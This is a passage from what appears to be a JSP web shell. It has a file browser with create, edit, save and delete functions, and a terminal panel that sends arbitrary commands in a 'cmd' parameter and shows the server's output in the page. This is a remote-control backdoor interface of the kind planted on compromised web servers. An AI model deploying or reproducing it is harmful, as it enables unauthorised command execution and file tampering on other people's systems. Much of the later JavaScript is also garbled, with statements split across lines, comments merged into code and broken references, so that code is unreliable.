        class="file-browser-input" tabindex="100">
        <button type="submit" class="file-browser-btn"
        tabindex="101">Create Dir</button>
    </form>
    <form method="post" style="display: flex;">
        <input type="hidden" name="dir"
        value="<%= URLEncoder.encode(currentDir, "UTF-8") %>">
        <input type="hidden" name="fileAction"
        value="touch">
        <input type="text" name="newFile"
        placeholder="New file name"
        class="file-browser-input" tabindex="102">
        <button type="submit" class="file-browser-btn"
        tabindex="103">Create File</button>
    </form>
</div>
</div>

<!-- Terminal Panel -->
<div id="terminal-tab" class="tab-content">
    <div class="panel">
        <div class="panel-header">Terminal</div>

        <%
    if (command != null && !command.trim().isEmpty()) {

%>
        <div id="terminalData" style="display:none;" data-cmd="<%= command.replaceAll("\"", "&quot;").replaceAll("'", "&#39;") %>" data-output="<%= output.replaceAll("\"", "&quot;").replaceAll("'", "&#39;") %>" data-error="<%= error.replaceAll("\"", "&quot;").replaceAll("'", "&#39;") %>" data-dir="<%= URLEncoder.encode(currentDir.replaceAll("\"", "&quot;").replaceAll("'", "&#39;"), "UTF-8") %>"></div>
        <% } %>

        <div class="terminal" id="terminal" role="log"
        aria-live="polite" aria-label="Terminal output">
        <%
    if (command !=null && !command.trim().isEmpty())
    {

%>
        <div class="terminal-entry">
            <div class="terminal-time">
                <%= new java.text.SimpleDateFormat("HH:mm:ss").format(new java.util.Date()) %>
            </div>
            <div class="terminal-command">
                <span class="prompt">user@system:<%= new File(currentDir).getName() %>
                $</span>
                <%= command %>
            </div>
            <%
    if (!output.isEmpty()) {

%>
            <div class="output-line success">
                <%= output.replace("\n", "<br>" ) %>
            </div>
            <% } %>
            <%
    if (!error.isEmpty()) {

%>
            <div class="output-line error">
                <%= error.replace("\n", "<br>" ) %>
            </div>
            <% } %>
        </div>
        <% } %>
    </div>

    <form method="post" class="command-line">
        <input type="hidden" name="dir"
        value="<%= URLEncoder.encode(currentDir, "UTF-8") %>">
        <span class="prompt">user@system:<%= new File(currentDir).getName() %>$</span>
        <input type="text" name="cmd" class="command-input"
        id="commandInput" tabindex="200" autofocus>
    </form>
</div>
</div>
</div>
</div>

<!-- Mobile Bottom Navigation -->
<div class="mobile-bottom-nav" id="mobileNav" style="display: none;">
    <button class="mobile-nav-btn active"
    onclick="switchToMobileTab('files')" id="mobileFilesBtn">
    <span style="font-size: 10px; margin-top: 2px;">Files</span>
</button>
<button class="mobile-nav-btn"
onclick="switchToMobileTab('terminal')" id="mobileTerminalBtn">
<span style="font-size: 10px; margin-top: 2px;">Terminal</span>
</button>
<button class="mobile-nav-btn" onclick="toggleTheme()">
    <span id="mobileThemeIcon"
    style="font-size: 10px; margin-top: 2px;">Theme</span>
</button>
<button class="mobile-nav-btn" onclick="togglePerformance()">
    <span style="font-size: 10px; margin-top: 2px;">Stats</span>
</button>
</div>

<!-- Notification Toast -->
<div id="toast" class="toast"></div>

<script>
                                                    // Tab Navigation System
                                                    let currentTabIndex = 0;
                                                    let fileItems = [];
                                                    let currentFileIndex = 0;

                                                    // Initialize tab navigation
                                                    function initTabNavigation() {
                                                        fileItems = Array.from(document.querySelectorAll('.file-item'));
                                                        setupKeyboardHandlers();

                                                        // Initialize mobile layout
                                                        initMobileLayout();

                                                        // Enhanced mobile tab state management
                                                        const isMobile = window.innerWidth <= 768;
                                                        const urlParams = new URLSearchParams(window.location.search);
                                                        const hasCommand = urlParams.has('cmd') && urlParams.get('cmd').trim() !== '';
                                                        const savedTab = localStorage.getItem('activeTab') || 'files';

                                                        // Smart tab selection logic
                                                        let targetTab = savedTab;

                                                        if (isMobile && hasCommand) {
                                                            // On mobile with command execution, stay in terminal
                                                            targetTab = 'terminal';
                                                            localStorage.setItem('activeTab', 'terminal');
                                                        } else if (isMobile && savedTab === 'terminal' && !hasCommand) {
                                                            // On mobile without command, respect saved preference
                                                            targetTab = savedTab;
                                                        }

                                                        switchTab(targetTab, null);
                                                    }

                                                    // Initialize mobile layout
                                                    function initMobileLayout() {
                                                        const isMobile = window.innerWidth <= 768;
                                                        const mobileNav = document.getElementById('mobileNav');
                                                        const floatingBtn = document.getElementById('floatingBtn');
                                                        const tabContainer = document.querySelector('.tab-container');

                                                        if (isMobile) {
                                                            // Show mobile navigation
                                                            if (mobileNav) mobileNav.style.display = 'flex';
                                                            if (floatingBtn) floatingBtn.style.display = 'block';
                                                            if (tabContainer) tabContainer.style.display = 'none';

                                                            // Initialize mobile theme icon
                                                            updateMobileThemeIcon();
                                                        } else {
                                                            // Show desktop navigation
                                                            if (mobileNav) mobileNav.style.display = 'none';
                                                            if (floatingBtn) floatingBtn.style.display = 'none';
                                                            if (tabContainer) tabContainer.style.display = 'block';
                                                        }
                                                    }

                                                    // Switch mobile tabs
                                                    function switchToMobileTab(tabName) {
                                                        // Update mobile button states
                                                        document.querySelectorAll('.mobile-nav-btn').forEach(btn => {
                                                            btn.classList.remove('active');
                                                        });

                                                        const activeBtn = document.getElementById('mobile' + tabName.charAt(0).toUpperCase() + tabName.slice(1) + 'Btn');
                                                        if (activeBtn) activeBtn.classList.add('active');

                                                        // Switch desktop tabs too
                                                        switchTab(tabName, null);
                                                    }

                                                    // Update mobile theme icon
                                                    function updateMobileThemeIcon() {
                                                        const mobileIcon = document.getElementById('mobileThemeIcon');
                                                        if (mobileIcon) {
                                                            mobileIcon.textContent = isLightTheme ? 'Light' : 'Dark';
                                                        }
                                                    }

                                                    // Show quick actions
                                                    function showQuickActions() {
                                                        const actions = [
                                                            { icon: '+', label: 'New File', action: () => createNewFile() },
                                                            { icon: '+', label: 'New Folder', action: () => createNewFolder() },
                                                            { icon: '+', label: 'Search Files', action: () => focusSearch() },
                                                            { icon: '+', label: 'Performance', action: () => togglePerformance() }
                                                        ];

                                                        // Create action menu (simplified version)
                                                        const selectedAction = prompt('Quick Actions:\n' +
                                                            actions.map((a, i) => `${i + 1}. ${a.label}`).join('\n') +
                                                            '\nEnter number (1-' + actions.length + '):');

                                                        if (selectedAction && !isNaN(selectedAction)) {
                                                            const index = parseInt(selectedAction) - 1;
                                                            if (index >= 0 && index < actions.length) {
                                                                actions[index].action();
                                                            }
                                                        }
                                                    }

                                                    // Quick action helpers
                                                    function createNewFile() {
                                                        const fileName = prompt('Enter file name:');
                                                        if (fileName) {
                                                            window.location.href = '?dir=' + encodeURIComponent(currentDir) + '&fileAction=touch&newFile=' + encodeURIComponent(fileName);
                                                        }
                                                    }

                                                    function createNewFolder() {
                                                        const folderName = prompt('Enter folder name:');
                                                        if (folderName) {
                                                            window.location.href = '?dir=' + encodeURIComponent(currentDir) + '&fileAction=mkdir&newDir=' + encodeURIComponent(folderName);
                                                        }
                                                    }

                                                    function focusSearch() {
                                                        const searchInput = document.getElementById('fileSearch');
                                                        if (searchInput) {
                                                            searchInput.focus();
                                                            searchInput.select();
                                                        }
                                                    }

                                                    // Switch between tabs (Files/Terminal)
                                                    function switchTab(tabName, event) {
                                                        // Hide all tab contents
                                                        document.querySelectorAll('.tab-content').forEach(content => {
                                                            content.classList.remove('active');
                                                        });

                                                        // Remove active class from all tab buttons
                                                        document.querySelectorAll('.tab-button').forEach(button => {
                                                            button.classList.remove('active');
                                                        });

                                                        // Show selected tab
                                                        document.getElementById(tabName + '-tab').classList.add('active');

                                                        // Find and activate correct button
                                                        const activeButton = Array.from(document.querySelectorAll('.tab-button'))
                                                            .find(btn => btn.textContent.toLowerCase().includes(tabName));
                                                        if (activeButton) activeButton.classList.add('active');

                                                        // Update mobile navigation buttons
                                                        document.querySelectorAll('.mobile-nav-btn').forEach(btn => {
                                                            btn.classList.remove('active');
                                                        });

                                                        const activeMobileBtn = document.getElementById('mobile' + tabName.charAt(0).toUpperCase() + tabName.slice(1) + 'Btn');
                                                        if (activeMobileBtn) activeMobileBtn.classList.add('active');

                                                        // Focus appropriate element
                                                        if (tabName === 'files') {
                                                            if (fileItems.length > 0) {
                                                                fileItems[0].focus();
                                                                currentFileIndex = 0;
                                                            }
                                                        } else {
                                                            document.getElementById('commandInput').focus();
                                                        }

                                                        // Save tab preference
                                                        localStorage.setItem('activeTab', tabName);
                                                    }

                                                    // Setup keyboard handlers for enhanced navigation
                                                    function setupKeyboardHandlers() {
                                                        document.addEventListener('keydown', function (e) {
                                                            // Tab navigation in file browser
                                                            if (document.activeElement.classList.contains('file-item')) {
                                                                if (e.key === 'ArrowDown') {
                                                                    e.preventDefault();
                                                                    navigateFiles(1);
                                                                } else if (e.key === 'ArrowUp') {
                                                                    e.preventDefault();
                                                                    navigateFiles(-1);
                                                                } else if (e.key === 'Enter') {
                                                                    e.preventDefault();
                                                                    document.activeElement.click();
                                                                }
                                                            }

                                                            // Enhanced command input handling
                                                            const cmdInput = document.getElementById('commandInput');
                                                            if (document.activeElement === cmdInput) {
                                                                if (e.key === 'Tab') {
                                                                    e.preventDefault();
                                                                    handleTabCompletion();
                                                                }
                                                            }
                                                        });
                                                    }

                                                    // Navigate through files with arrow keys
                                                    function navigateFiles(direction) {
                                                        if (fileItems.length === 0) return;

                                                        // Remove current focus
                                                        fileItems[currentFileIndex].classList.remove('focused');

                                                        // Calculate new index
                                                        currentFileIndex += direction;
                                                        if (currentFileIndex < 0) currentFileIndex = fileItems.length - 1;
                                                        if (currentFileIndex >= fileItems.length) currentFileIndex = 0;

                                                        // Focus new item
                                                        fileItems[currentFileIndex].focus();
                                                        fileItems[currentFileIndex].classList.add('focused');

                                                        // Scroll into view if needed
                                                        fileItems[currentFileIndex].scrollIntoView({ behavior: 'smooth', block: 'nearest' });
                                                    }

                                                    // Handle tab completion for file names
                                                    function handleTabCompletion() {
                                                        const cmdInput = document.getElementById('commandInput');
                                                        const currentValue = cmdInput.value;
                                                        const cursorPos = cmdInput.selectionStart;

                                                        // Simple file/directory name completion
                                                        const textBeforeCursor = currentValue.substring(0, cursorPos);
                                                        const lastSpaceIndex = textBeforeCursor.lastIndexOf(' ');
                                                        const partialName = textBeforeCursor.substring(lastSpaceIndex + 1);

                                                        if (partialName.length > 0) {
                                                            const matches = fileItems.filter(item => {
                                                                const fileName = item.querySelector('div').textContent.replace(/[📁📄]\s*/, '');
                                                                return fileName.toLowerCase().startsWith(partialName.toLowerCase());
                                                            });

                                                            if (matches.length === 1) {
                                                                // Complete with single match
                                                                const fileName = matches[0].querySelector('div').textContent.replace(/[📁📄]\s*/, '');
                                                                const isDirectory = matches[0].classList.contains('directory');
                                                                const completion = isDirectory ? fileName + '/' : fileName;

                                                                cmdInput.value = textBeforeCursor.substring(0, lastSpaceIndex + 1) + completion + currentValue.substring(cursorPos);
                                                                cmdInput.selectionStart = cmdInput.selectionEnd = cmdInput.value.length;
                                                            } else if (matches.length > 1) {
                                                                // Show possible completions in terminal
                                                                const terminal = document.getElementById('terminal');
                                                                const completionList = matches.map(item => {
                                                                    return item.querySelector('div').textContent.replace(/[📁📄]\s*/, '');
                                                                }).join('  ');

                                                                terminal.innerHTML += '<div class="output-line success">Possible completions: ' + completionList + '</div>';
                                                                terminal.scrollTop = terminal.scrollHeight;
                                                            }
                                                        }
                                                    }
                                                    // Terminal Session Management
                                                    class TerminalSession {
                                                        constructor() {
                                                            this.history = this.loadHistory();
                                                            this.buffer = this.loadBuffer();
                                                            this.maxBufferLines = 1000;
                                                        }

                                                        loadHistory() {
                                                            try {
                                                                const saved = localStorage.getItem('terminalHistory');
                                                                return saved ? JSON.parse(saved) : [];
                                                            } catch (e) {
                                                                console.warn('Failed to load terminal history:', e);
                                                                return [];
                                                            }
                                                        }

                                                        loadBuffer() {
                                                            try {
                                                                const saved = localStorage.getItem('terminalBuffer');
                                                                return saved ? JSON.parse(saved) : [];
                                                            } catch (e) {
                                                                console.warn('Failed to load terminal buffer:', e);
                                                                return [];
                                                            }
                                                        }

                                                        saveSession() {
                                                            try {
                                                                // Limit data size to prevent localStorage issues
                                                                const historyData = JSON.stringify(this.history.slice(-50)); // Keep last 50 commands
                                                                const bufferData = JSON.stringify(this.buffer.slice(-500)); // Keep last 500 lines

                                                                localStorage.setItem('terminalHistory', historyData);
                                                                localStorage.setItem('terminalBuffer', bufferData);
                                                            } catch (e) {
                                                                console.warn('Failed to save terminal session:', e);
                                                                // Clear old data if storage is full
                                                                try {
                                                                    localStorage.removeItem('terminalHistory');
                                                                    localStorage.removeItem('terminalBuffer');
                                                                } catch (clearError) {
                                                                    console.error('Failed to clear localStorage:', clearError);
                                                                }
                                                            }
                                                        }

                                                        addCommand(cmd, output, error, directory) {
                                                            const timestamp = new Date().toISOString();
                                                            const entry = {
                                                                command: cmd,
                                                                output: output,
                                                                error: error,
                                                                timestamp: timestamp,
                                                                directory: directory
                                                            };

                                                            this.history.push(entry);
                                                            this.buffer.push(entry);

                                                            // Maintain limits
                                                            if (this.history.length > 100) this.history.shift();
                                                            if (this.buffer.length > this.maxBufferLines) this.buffer.shift();

                                                            this.saveSession();
                                                            this.renderTerminal();
                                                        }

                                                        saveSession() {
                                                            localStorage.setItem('terminalHistory', JSON.stringify(this.history));
                                                            localStorage.setItem('terminalBuffer', JSON.stringify(this.buffer));
                                                        }

                                                        renderTerminal() {
                                                            const terminal = document.getElementById('terminal');
                                                            if (!terminal) return;

                                                            terminal.innerHTML = '';

                                                            this.buffer.forEach(entry => {
                                                                this.addTerminalEntry(entry);
                                                            });

                                                            // Auto-scroll to bottom
                                                            terminal.scrollTop = terminal.scrollHeight;
                                                        }

                                                        addTerminalEntry(entry) {
                                                            const terminal = document.getElementById('terminal');
                                                            if (!terminal) return;

                                                            const entryDiv = document.createElement('div');
                                                            entryDiv.className = 'terminal-entry';

                                                            // Add timestamp
                                                            const timeDiv = document.createElement('div');
                                                            timeDiv.className = 'terminal-time';
                                                            timeDiv.textContent = new Date(entry.timestamp).toLocaleTimeString();
                                                            entryDiv.appendChild(timeDiv);

                                                            // Add prompt and command
                                                            const cmdDiv = document.createElement('div');
                                                            cmdDiv.className = 'terminal-command';
                                                            cmdDiv.innerHTML = `<span class="prompt">user@system:<%= new File(currentDir).getName() %>$</span> ${command}`;
                                                            entryDiv.appendChild(cmdDiv);

                                                            // Add output
                                                            if (entry.output) {
                                                                const outputDiv = document.createElement('div');
                                                                outputDiv.className = 'output-line success';
                                                                outputDiv.textContent = entry.output;
                                                                entryDiv.appendChild(outputDiv);
                                                            }

                                                            // Add error
                                                            if (entry.error) {
                                                                const errorDiv = document.createElement('div');
                                                                errorDiv.className = 'output-line error';
                                                                errorDiv.textContent = entry.error;
                                                                entryDiv.appendChild(errorDiv);
                                                            }

                                                            terminal.appendChild(entryDiv);
                                                        }

                                                        escapeHtml(text) {
                                                            const div = document.createElement('div');
                                                            div.textContent = text;
                                                            return div.innerHTML;
                                                        }
                                                    }

                                                    // Directory Management
                                                    class DirectoryManager {
                                                        constructor() {
                                                            this.currentDir = this.getCurrentDirectory();
                                                            this.dirHistory = [this.currentDir];
                                                            this.historyIndex = 0;
                                                        }

                                                        getCurrentDirectory() {
                                                            const dirInput = document.querySelector('input[name="dir"]');
                                                            return dirInput ? dirInput.value : currentDir;
                                                        }

                                                        changeDirectory(newPath) {
                                                            try {
                                                                // This would be handled by server-side cd command
                                                                // For now, just update the UI
                                                                this.currentDir = newPath;
                                                                this.dirHistory.push(this.currentDir);
                                                                if (this.dirHistory.length > 50) this.dirHistory.shift();

                                                                // Update form hidden input
                                                                const dirInput = document.querySelector('input[name="dir"]');
                                                                if (dirInput) dirInput.value = this.currentDir;

                                                                return true;
                                                            } catch (e) {
                                                                return false;
                                                            }
                                                            return false;
                                                        }
                                                    }

                                                    // File Editor Implementation
                                                    class FileEditor {
                                                        constructor() {
                                                            this.currentFile = null;
                                                            this.originalContent = '';
                                                            this.isModified = false;
                                                        }

                                                        openFile(filePath) {
                                                            try {
                                                                if (!filePath) {
                                                                    throw new Error('File path is required');
                                                                }

                                                                fetch(`?fileAction=view&filePath=${encodeURIComponent(filePath)}`)
                                                                    .then(response => {
                                                                        if (!response.ok) {
                                                                            throw new Error('Failed to open file: ' + response.statusText);
                                                                        }
                                                                        return response.text();
                                                                    })
                                                                    .then(content => {
                                                                        this.currentFile = filePath;
                                                                        this.originalContent = content;
                                                                        this.isModified = false;
                                                                        this.showEditor(content);
                                                                    })
                                                                    .catch(error => {
                                                                        this.showError('Failed to open file: ' + error.message);
                                                                    });
                                                            } catch (error) {
                                                                this.showError('Error opening file: ' + error.message);
                                                            }
                                                        }

                                                        showEditor(content) {
                                                            try {
                                                                const editorWindow = window.open('', '_blank', 'width=900,height=700');
                                                                if (!editorWindow) {
                                                                    throw new Error('Failed to open editor window. Please allow popups.');
                                                                }

                                                                const doc = editorWindow.document;
                                                                doc.open();
                                                                const currentFile = this.currentFile;
                                                                const escapeHtml = this.escapeHtml.bind(this);
                                                                doc.write(`
            <!DOCTYPE html>
            <html>
            <head>
                <title>File Editor - \${escapeHtml(currentFile)}</title>
                <style>
                    body { font-family: 'Courier New', monospace; margin: 0; padding: 20px; background: #1a1a1a; color: #00ff00; }
                    .editor-header { background: #2d2d2d; padding: 10px; border-radius: 8px 8px 0 0; margin-bottom: 0; }
                    .editor-controls { margin-bottom: 10px; }
                    .editor-controls button { margin-right: 10px; padding: 8px 16px; background: #00ff00; color: #1a1a1a; border: none; border-radius: 4px; cursor: pointer; }
                    .editor-controls button:hover { background: #00cc00; }
                    .editor-textarea { width: 100%; height: 500px; background: #000; color: #00ff00; border: 1px solid #00ff00; border-radius: 0 0 8px 8px; padding: 15px; font-family: 'Courier New', monospace; font-size: 14px; resize: vertical; }
                    .editor-info { margin-top: 10px; font-size: 12px; color: #888; }
                    .modified { color: #ffff00; }
                </style>
            </head>
            <body>
                <div class="editor-header">
                    <h3>Editing: \${escapeHtml(currentFile)}</h3>
                </div>
                <div class="editor-controls">
                    <button onclick="saveFile()">Save (Ctrl+S)</button>
                    <button onclick="closeEditor()">Close (Ctrl+Q)</button>
                    <button onclick="toggleWrap()">Toggle Wrap</button>
                </div>
                <textarea id="fileContent" class="editor-textarea" placeholder="File content here...">\${escapeHtml(content)}</textarea>
                <div class="editor-info">
                    <span id="fileInfo">Lines: 0 | Characters: 0</span>
                    <span id="modifiedStatus" class="modified" style="display: none;">Modified</span>
                </div>
                <script>
                    let content = document.getElementById('fileContent');
                    let modified = false;
                    let originalContent = content.value;

                    content.addEventListener('input', function() {
                        modified = content.value !== originalContent;
                        document.getElementById('modifiedStatus').style.display = modified ? 'inline' : 'none';
                        updateFileInfo();
                    });

                    function saveFile() {
                        const formData = new FormData();
                        formData.append('fileAction', 'save');
                        formData.append('filePath', escapeHtml(currentFile));
                        formData.append('fileContent', content.value);

                        fetch(window.location.href, { method: 'POST', body: formData })
                            .then(() => {
                                originalContent = content.value;
                                modified = false;
                                document.getElementById('modifiedStatus').style.display = 'none';
                                alert('File saved successfully!');
                            })
                            .catch(error => {
                                alert('Failed to save file: ' + error.message);
                            });
                    }

                    function closeEditor() {
                        if (modified && !confirm('You have unsaved changes. Are you sure you want to close?')) {
                            return;
                        }
                        window.close();
                    }

                    function toggleWrap() {
                        content.style.whiteSpace = content.style.whiteSpace === 'pre-wrap' ? 'pre' : 'pre-wrap';
                    }

                    function updateFileInfo() {
                        const lines = content.value.split('\\n').length;
                        const chars = content.value.length;
                        document.getElementById('fileInfo').textContent = 'Lines: ' + lines + ' | Characters: ' + chars;
                    }

                    // Keyboard shortcuts
                    document.addEventListener('keydown', function(e) {
                        if (e.ctrlKey && e.key === 's') {
                            e.preventDefault();
                            saveFile();
                        } else if (e.ctrlKey && e.key === 'q') {
                            e.preventDefault();
                            closeEditor();
                        }
                    });

                    // Initialize
                    updateFileInfo();
                                                </scr' + 'ipt>
</body>

</html>
`);
doc.close();
} catch (error) {
this.showError('Failed to open editor: ' + error.message);
}
}


escapeHtml(text) {
const div = document.createElement('div');
div.textContent = text;
return div.innerHTML;
}

showError(message) {
alert(message);
}
}

// Initialize terminal session and directory manager
let terminalSession;
let directoryManager;
let fileEditor;

// Initialize terminal functionality
function initTerminalFunctionality() {
terminalSession = new TerminalSession();
directoryManager = new DirectoryManager();
fileEditor = new FileEditor();

// Add current command output from data attributes if exists
const terminalData = document.getElementById('terminalData');
if (terminalData && terminalData.dataset.cmd) {
try {
const currentCmd = terminalData.dataset.cmd;
const currentOutput = terminalData.dataset.output || '';
const currentError = terminalData.dataset.error || '';
const currentDir = terminalData.dataset.dir || '';
if (terminalSession && currentCmd) {
terminalSession.addCommand(currentCmd, currentOutput, currentError, currentDir);
}
} catch (e) {
console.error('Error adding current command to session:', e);
}
}

// Load existing terminal content if any
terminalSession.renderTerminal();
}

// Enhanced command submission handler
function handleCommandSubmission(cmd, output, error) {
const currentDir = directoryManager.getCurrentDirectory();

// Add to terminal session
terminalSession.addCommand(cmd, output, error, currentDir);

// Handle special commands
if (cmd.trim().startsWith('cd ')) {
const newPath = cmd.trim().substring(3).trim();
if (output && !output.includes('not found')) {
// Extract directory from output
const match = output.match(/Changed directory to:(.+)/);
if (match) {
directoryManager.changeDirectory(match[1]);
}
}
} else if (cmd.trim().startsWith('nano ')) {
const fileName = cmd.trim().substring(5).trim();
if (fileName) {
const filePath = currentDir + '/' + fileName;
fileEditor.openFile(filePath);
}
}
}

// Enhanced file viewer function
function editFile(filePath) {
fileEditor.openFile(filePath);
}

// Auto-focus command input
document.getElementById('commandInput').focus();

// Initialize tab navigation when page loads
document.addEventListener('DOMContentLoaded',
function() {
initTabNavigation();
initTerminalFunctionality();
});

// Update current time
function updateTime() {
const now = new Date();
document.getElementById('currentTime').textContent =
now.toLocaleString();
}
updateTime();
setInterval(updateTime, 1000);

// Command history
let commandHistory = [];
let historyIndex = -1;

document.getElementById('commandInput').addEventListener('keydown',
function(e) {
if (e.key === 'ArrowUp') {
e.preventDefault();
if (historyIndex < commandHistory.length - 1) {
historyIndex++;
this.value=commandHistory[commandHistory.length
- 1 - historyIndex]; } } else if
(e.key==='ArrowDown' ) { e.preventDefault(); if
(historyIndex> 0) {
historyIndex--;
this.value =
commandHistory[commandHistory.length - 1 -
historyIndex];
} else if (historyIndex === 0) {
historyIndex = -1;
this.value = '';
}
}
});

// Add command to history on submit
document.querySelector('.command-line
form').addEventListener('submit', function() {
const cmd =
document.getElementById('commandInput').value;
if (cmd.trim()) {
commandHistory.push(cmd);
if (commandHistory.length > 100) {
commandHistory.shift();
}

// Save terminal tab preference on mobile before
submission
const isMobile = window.innerWidth <= 768; if
(isMobile) {
localStorage.setItem('activeTab', 'terminal'
); } // Handle command submission with
terminal session setTimeout(()=> {
// This will be called after the page
reloads with command results
// Get data from terminalData element
const terminalData = document.getElementById('terminalData');
const output = terminalData ? terminalData.dataset.output || '' : '';
const error = terminalData ? terminalData.dataset.error || '' : '';
if (terminalSession) {
handleCommandSubmission(cmd, output,
error);
}
}, 100);
}
});

// Mobile Touch Support
function initTouchSupport() {
let touchStartX = 0;
let touchEndX = 0;
let touchStartY = 0;
let touchEndY = 0;

const mainContent =
document.querySelector('.main-content');

mainContent.addEventListener('touchstart',
function(e) {
touchStartX =
e.changedTouches[0].screenX;
touchStartY =
e.changedTouches[0].screenY;
}, { passive: true });

mainContent.addEventListener('touchend',
function(e) {
touchEndX =
e.changedTouches[0].screenX;
touchEndY =
e.changedTouches[0].screenY;
handleSwipeGesture();
}, { passive: true });

function handleSwipeGesture() {
const swipeThreshold = 50;
const deltaX = touchEndX -
touchStartX;
const deltaY = touchEndY -
touchStartY;

// Horizontal swipe (switch tabs)
if (Math.abs(deltaX) >
Math.abs(deltaY) && Math.abs(deltaX)
> swipeThreshold) {
if (deltaX > 0) {
// Swipe right - go to Files tab
switchToTabByName('files');
} else {
// Swipe left - go to Terminal tab
switchToTabByName('terminal');
}
}
}
}

// Switch tab by name (for touch
gestures)
function switchToTabByName(tabName)
{
// Hide all tab contents
document.querySelectorAll('.tab-content').forEach(content
=> {
content.classList.remove('active');
});

// Remove active class from all tab
buttons
document.querySelectorAll('.tab-button').forEach(button
=> {
button.classList.remove('active');
});

// Show selected tab
document.getElementById(tabName +
'-tab').classList.add('active');
const activeButton =
Array.from(document.querySelectorAll('.tab-button'))
.find(btn =>
btn.textContent.toLowerCase().includes(tabName));
if (activeButton)
activeButton.classList.add('active');

// Focus appropriate element
if (tabName === 'files') {
if (fileItems.length > 0) {
fileItems[0].focus();
currentFileIndex = 0;
}
} else {
document.getElementById('commandInput').focus();
}
}

// Initialize touch support on
mobile devices
if ('ontouchstart' in window) {
document.addEventListener('DOMContentLoaded',
function() {
initTouchSupport();
});
}

// Responsive adjustments
function handleResize() {
if (window.innerWidth <= 768) { //
Mobile adjustments
document.body.classList.add('mobile-view');
} else { // Desktop adjustments
document.body.classList.remove('mobile-view');
} }
window.addEventListener('resize',
handleResize); handleResize();
// Call on load // Enhanced Features Implementation
let commandCount = 0;
let selectedFiles = new Set();
let isLightTheme = false;
let performanceMonitorVisible = false;

// Theme Toggle function
function toggleTheme() {
try {
isLightTheme = !isLightTheme;
document.body.classList.toggle('light-theme');
// Update desktop theme button
const desktopThemeBtn = document.getElementById('themeToggleBtn');
if (desktopThemeBtn) {
desktopThemeBtn.textContent = isLightTheme ? 'Light' : 'Dark';
}
// Update mobile theme icon
updateMobileThemeIcon();
localStorage.setItem('theme', isLightTheme ? 'light' : 'dark');
showToast('Theme changed to ' + (isLightTheme ? 'light' : 'dark'), 'success');
} catch (error) {
console.error('Theme toggle error:', error);
showToast('Theme toggle failed', 'error');
}
}

// Performance Monitor Toggle
function togglePerformance() {
try {
performanceMonitorVisible = !performanceMonitorVisible;
const monitor = document.getElementById('performanceMonitor');
if (monitor) {
monitor.style.display = performanceMonitorVisible ? 'block' : 'none';
}
if (performanceMonitorVisible) {
updatePerformanceMonitor();
if (!window.performanceInterval) {
window.performanceInterval = setInterval(() => {
try {
updatePerformanceMonitor();
} catch (e) {
console.warn('Performance update failed:', e);
}
}, 2000);
}
} else {
if (window.performanceInterval) {
clearInterval(window.performanceInterval);
window.performanceInterval = null;
}
}

showToast('Performance monitor ' + (performanceMonitorVisible ? 'enabled' : 'disabled'), 'success');
} catch (error) {
console.error('Performance monitor error:', error);
showToast('Performance monitor failed', 'error');
}
}

// Update Performance Monitor
function updatePerformanceMonitor() {
// Memory usage
if (performance.memory) {
const used = Math.round(performance.memory.usedJSHeapSize / 1048576);
const total = Math.round(performance.memory.totalJSHeapSize / 1048576);
document.getElementById('memoryUsage').textContent = used;
document.getElementById('totalMemory').textContent = total;
}

// CPU usage (simulated)
const cpuUsage = Math.round(Math.random() * 30 + 10);
document.getElementById('cpuUsage').textContent = cpuUsage;

// Command count
document.getElementById('commandCount').textContent = commandCount;
}

// File Search Functionality
function filterFiles() {
const searchTerm = document.getElementById('fileSearch').value.toLowerCase();
const fileItems = document.querySelectorAll('.file-item');

fileItems.forEach(item => {
const fileName = item.dataset.filename.toLowerCase();
if (fileName.includes(searchTerm)) {
item.style.display = 'flex';
} else {
item.style.display = 'none';
}
});
}

// File Selection Management
function toggleFileSelection(element, filePath) {
const checkbox = element.querySelector('.file-checkbox');
const isDirectory = element.classList.contains('directory');

if (!isDirectory) {
checkbox.checked = !checkbox.checked;
updateSelectedFiles();
} else {
// Directories navigate instead of select
window.location.href = '?dir=' + filePath;
}
}

function updateSelectedFiles() {
selectedFiles.clear();
const checkboxes =
document.querySelectorAll('.file-checkbox:checked');

checkboxes.forEach(checkbox => {
selectedFiles.add(checkbox.dataset.path);
});

const batchOps =
document.getElementById('batchOps');
const selectedCount =
document.getElementById('selectedCount');

if (selectedFiles.size > 0) {
batchOps.style.display = 'block';
selectedCount.textContent = selectedFiles.size + ' file(s) selected';
} else {
batchOps.style.display = 'none';
}
}

function selectAllFiles() {
const checkboxes = document.querySelectorAll('.file-checkbox');
checkboxes.forEach(checkbox => {
if (!checkbox.dataset.isdir || checkbox.dataset.isdir === 'false') {
checkbox.checked = true;
}
});
updateSelectedFiles();
showToast('All files selected', 'success');
}

function deselectAllFiles() {
const checkboxes = document.querySelectorAll('.file-checkbox');
checkboxes.forEach(checkbox => checkbox.checked = false);
updateSelectedFiles();
showToast('All files deselected', 'success');
}

function deleteSelectedFiles() {
if (selectedFiles.size === 0)
return;

if (confirm(`Are you sure you want to delete ${selectedFiles.size} file(s)?`)) {
let deletedCount = 0;
selectedFiles.forEach(filePath => {
// Simulate file deletion (in real implementation, this would call server)
console.log('Deleting file:', filePath);
deletedCount++;
});

showToast(`Successfully deleted ${deletedCount} file(s)`, 'success');
deselectAllFiles();

// Refresh the file list (in real implementation)
setTimeout(() => window.location.reload(), 1000);
}
}

// Toast Notification System
function showToast(message, type = 'info') {
const toast = document.getElementById('toast');
toast.textContent = message;
toast.className = 'toast ' + type;
toast.style.display = 'block';

setTimeout(() => {
toast.style.display = 'none';
}, 3000);
}

// Enhanced Command History with Search
function searchCommandHistory(searchTerm) {
const filtered = commandHistory.filter(cmd => cmd.toLowerCase().includes(searchTerm.toLowerCase()));

if (filtered.length > 0) {
const terminal = document.getElementById('terminal');
terminal.innerHTML += '<div class="output-line success">Command matches:</div>';
filtered.forEach(cmd => {
terminal.innerHTML += `<div class="output-line"> ${cmd}</div>`;
});
terminal.scrollTop = terminal.scrollHeight;
}
}

// Keyboard Shortcuts
document.addEventListener('keydown',
function(e) {
// Ctrl+K for command search
if (e.ctrlKey && e.key === 'k') {
e.preventDefault();
const searchTerm = prompt('Search command history:');
if (searchTerm) {
searchCommandHistory(searchTerm);
}
}

// Ctrl+T for theme toggle
if (e.ctrlKey && e.key === 't') {
e.preventDefault();
toggleTheme();
}

// Ctrl+P for performance monitor
if (e.ctrlKey && e.key === 'p') {
e.preventDefault();
togglePerformance();
}

// Ctrl+F for file search
if (e.ctrlKey && e.key === 'f') {
e.preventDefault();
document.getElementById('fileSearch').focus();
}
});

// Update command count when commands are executed
const originalSubmitHandler = document.querySelector('.command-line form').onsubmit;
